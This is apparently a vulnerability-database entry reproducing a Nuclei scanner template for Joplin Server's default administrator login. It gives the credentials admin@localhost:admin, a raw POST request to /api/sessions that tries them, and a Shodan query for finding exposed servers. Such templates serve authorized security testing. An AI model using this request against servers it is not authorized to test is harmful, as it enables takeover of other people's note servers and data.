---
title: 'joplin-default-login: Joplin - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Joplin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/joplin/joplin-default-login.yaml
biupoc_url: https://poc.biu.life/ti/_qRSdQjNkKov6XpvWE5G0jKxyE09biVUyjHRH-jmqU06A6WbZro7pNJXq1GYJ2Xwq_WwSLyT8r1GzA
references:
- https://pentest-tools.com/vulnerabilities-exploits/joplin-default-login_27280
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/joplin/joplin-default-login.yaml
- https://s4e.io/tools/joplin-default-login-detection-scanner
- https://github.com/laurent22/joplin/blob/dev/packages/server/README.md
- https://techoverflow.net/2023/05/22/joplin-default-username-password/
- https://leduccc.medium.com/setting-up-your-own-joplin-server-note-taking-solution-on-docker-with-portainer-9bc955dcb2dd
- https://docs.techdox.nz/joplin/
- https://www.reddit.com/r/selfhosted/comments/1fb6g43/first_login_joplin_with_docker_compose/
---

# joplin-default-login: Joplin - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_qRSdQjNkKov6XpvWE5G0jKxyE09biVUyjHRH-jmqU06A6WbZro7pNJXq1GYJ2Xwq_WwSLyT8r1GzA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Joplin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Joplin Server installations are vulnerable to default administrative credentials. The system ships with a default admin account using the credentials admin@localhost:admin. Attackers can leverage these default credentials to gain administrative access to the Joplin Server instance, potentially compromising sensitive user data and system functionality.

## PoC

```yaml
id: joplin-default-login

info:
  name: Joplin - Default Login
  author: pussycat0x
  severity: high
  description: |
    Joplin Server installations are vulnerable to default administrative credentials. The system ships with a default admin account using the credentials admin@localhost:admin. Attackers can leverage these default credentials to gain administrative access to the Joplin Server instance, potentially compromising sensitive user data and system functionality.
  metadata:
    verified: true
    shodan-query: 'title:"Joplin Server"'
    max-request: 1
  tags: joplin,oss,default-login,vuln

variables:
  username: admin@localhost
  password: admin

http:
  - raw:
      - |
        POST /api/sessions HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
          "email": "{{username}}",
          "password": "{{password}}"
        }

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body,"user_id","id")'
          - 'contains(content_type,"application/json")'
        condition: and
# digest: 490a00463044022022de2b1b75e25e9b2345f08ddb1391df037c97ebe452d5c78f743c9dee5a2b83022003c11511b58c096898cc129e7990455b5d92f4017e647ccf4c404cf7a66bf4d3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_joplin-default-login-joplin-default-login.yaml`](../../pocs/2025/2025_joplin-default-login-joplin-default-login.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/joplin-default-login_27280
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/joplin/joplin-default-login.yaml
- https://s4e.io/tools/joplin-default-login-detection-scanner
- https://github.com/laurent22/joplin/blob/dev/packages/server/README.md
- https://techoverflow.net/2023/05/22/joplin-default-username-password/
- https://leduccc.medium.com/setting-up-your-own-joplin-server-note-taking-solution-on-docker-with-portainer-9bc955dcb2dd
- https://docs.techdox.nz/joplin/
- https://www.reddit.com/r/selfhosted/comments/1fb6g43/first_login_joplin_with_docker_compose/
